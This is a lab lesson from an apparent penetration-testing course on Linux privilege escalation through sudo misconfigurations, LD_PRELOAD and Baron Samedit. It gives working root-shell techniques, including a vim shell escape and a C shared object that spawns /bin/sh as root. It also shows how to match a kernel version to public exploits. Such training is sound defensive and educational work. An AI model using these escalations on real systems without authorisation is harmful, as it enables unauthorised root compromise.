---
title: sudo Misconfig and Kernel Exploits
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [05-linux-privesc/01-methodology-and-linpeas]
tools: [sudo, gcc, searchsploit, gtfobins]
lab-safe: yes
---

# Lesson 05.04 — sudo Misconfig and Kernel Exploits

> After this lesson you can exploit permissive sudo rules (incl. `LD_PRELOAD` and known sudo CVEs) and, as a last resort, use a kernel exploit to get root.

## 1. Concept

Two more roads to root:

- **sudo misconfiguration:** `sudo -l` shows commands you may run as root. Many can be made to spawn a shell (GTFOBins), and some sudo *versions* have CVEs (e.g. Baron Samedit) that give root from any allowed command.
- **Kernel exploit:** the OS kernel itself is vulnerable; a local exploit gives root. Powerful but risky — it can crash the box. Always your *last* option.

Analogy: sudo misconfig is being handed a key that opens more than intended. A kernel exploit is dynamiting the vault door — effective, but it might bring the ceiling down.

New terms (→ `GLOSSARY.md`): **sudoers**, **`LD_PRELOAD`**, **Baron Samedit (CVE-2021-3156)**, **kernel LPE**, **Dirty Pipe/DirtyCow**.

## 2. Why it matters

- **Defender's view:** audit sudoers (no `ALL`, no shell-spawning binaries, `env_reset`), and patch the kernel — Dirty Pipe/DirtyCow/Samedit are all patch-management failures.
- **Attacker's view:** `sudo -l` is the single highest-yield privesc check; when nothing else works, a kernel matching `uname -a` to a public exploit is the fallback.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `sudo -l` | List allowed sudo commands (check first) |
| `sudo <binary>` + GTFOBins "Sudo" | Shell out via an allowed binary |
| `sudo LD_PRELOAD=/tmp/x.so <cmd>` | Load your library as root (if `env_keep`) |
| `sudo --version` | Check for sudo CVEs |
| `uname -a; cat /etc/os-release` | Kernel + distro for kernel-exploit matching |
| `searchsploit linux kernel <ver>` | Find a kernel LPE |

## 4. Demonstration

**sudo GTFOBins** — `sudo -l` shows you may run `vim` as root:

```text
(root) NOPASSWD: /usr/bin/vim
```

```bash
sudo vim -c ':!/bin/sh'
# :!/bin/sh spawns a root shell
# id → uid=0(root)
```

**`LD_PRELOAD`** — if `sudo -l` shows `env_keep += LD_PRELOAD`:

```c
// x.c
#include <stdlib.h>
void _init(){ setuid(0); system("/bin/sh"); }
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/x.so x.c
sudo LD_PRELOAD=/tmp/x.so find    # any allowed command
# → root shell
```

**sudo CVE (Baron Samedit, CVE-2021-3156)** affects sudo < 1.9.5p2 — works even without a usable rule:

```bash
sudo --version        # 1.8.31 → vulnerable
searchsploit baron samedit
# compile and run the public PoC → root
```

**Kernel exploit (last resort):**

```bash
uname -a               # e.g. 5.8.0 → Dirty Pipe territory
searchsploit linux kernel 5.8
# read, compile on-target (match arch), run; expect possible instability
```

What to notice: exhaust sudo/SUID/cron/caps first. Kernel exploits can panic the machine — on the exam, snapshot/revert awareness matters, and they can lose you the box if they crash it.

## 5. Hands-on practice

Target: *a lab box with a low-priv shell.*

1. `sudo -l`; if a binary is allowed, root it via its GTFOBins "Sudo" entry.
2. If `LD_PRELOAD`/`env_keep` is present, build and use the shared object.
3. Check `sudo --version` against known CVEs.
4. As a separate exercise on an intentionally old box, match `uname -a` to a kernel LPE and run it.
5. Note which methods are "safe" vs "may crash the box."

## 6. Verification

- [ ] I read `sudo -l` and exploited an allowed command.
- [ ] I understand when `LD_PRELOAD` applies.
- [ ] I checked the sudo version for CVEs.
- [ ] I can match a kernel version to a public LPE (and know the risk).

## 7. Check yourself

1. Why is `sudo -l` the first privesc check you run?
2. What condition makes `LD_PRELOAD` privesc possible?
3. Why are kernel exploits a last resort?
4. How do you find a kernel exploit for a given box?

(Answers at the bottom.)

## 8. Ethics and safety note

Kernel exploits can crash or corrupt a live system — never run them outside a lab or without authorization and a revert plan. sudo abuse is full root; lab/authorized only. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save `sudo -l` output, the method used, and (for kernel exploits) the exact CVE/PoC to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add linux-privesc 05.04 (sudo and kernel)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `LD_PRELOAD` ignored | `env_reset` set | Needs `env_keep`/`SETENV`; use GTFOBins method instead |
| GTFOBins shell drops privs | Wrong escape | Use the exact "Sudo" entry; try `-p` where relevant |
| Kernel PoC won't compile | Missing headers/arch | Compile on a matching box; try precompiled; check `gcc -m32` |
| Kernel PoC crashes box | Unstable exploit | Expected risk; revert snapshot; prefer other paths |

## Further reading

- GTFOBins "Sudo" entries; sudo CVE advisories; HackTricks kernel-exploit list; `linux-exploit-suggester`.

## Answers

1. A permissive sudo rule is a fast, reliable, low-risk path to root and costs one command to check.
2. The sudoers config preserves `LD_PRELOAD` across sudo (`env_keep`), so your library loads into a root process.
3. They can crash or destabilize the system and are less reliable; safer misconfig paths should be exhausted first.
4. Match `uname -a`/distro to `searchsploit`/`linux-exploit-suggester` output, then read and compile the matching PoC.
